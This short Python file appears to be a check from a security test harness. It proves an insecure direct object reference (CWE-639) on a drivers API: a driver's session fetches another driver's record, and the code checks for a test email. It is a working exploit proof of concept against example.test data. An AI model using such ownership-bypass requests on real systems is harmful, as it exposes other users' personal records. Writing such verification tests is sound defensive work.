"""V-09 IDOR (CWE-639) — GET /api/v1/drivers/{id} does not check record ownership."""

from __future__ import annotations

from common import http

VULN_ID = "V-09"
TITLE = "IDOR"


def exploit(ctx):
    resp = http("GET", ctx.url("/api/v1/drivers/2"), headers=ctx.auth("driver"))
    if resp.status == 200:
        data = resp.json() or {}
        if data.get("email") == "carlos.mendoza@example.test":
            return True, (
                "session of driver 1 (conductor.demo) read driver 2 record "
                f"(email c***@example.test, document 1*******2)"
            )
    return False, f"HTTP {resp.status}: {resp.body[:140]}"
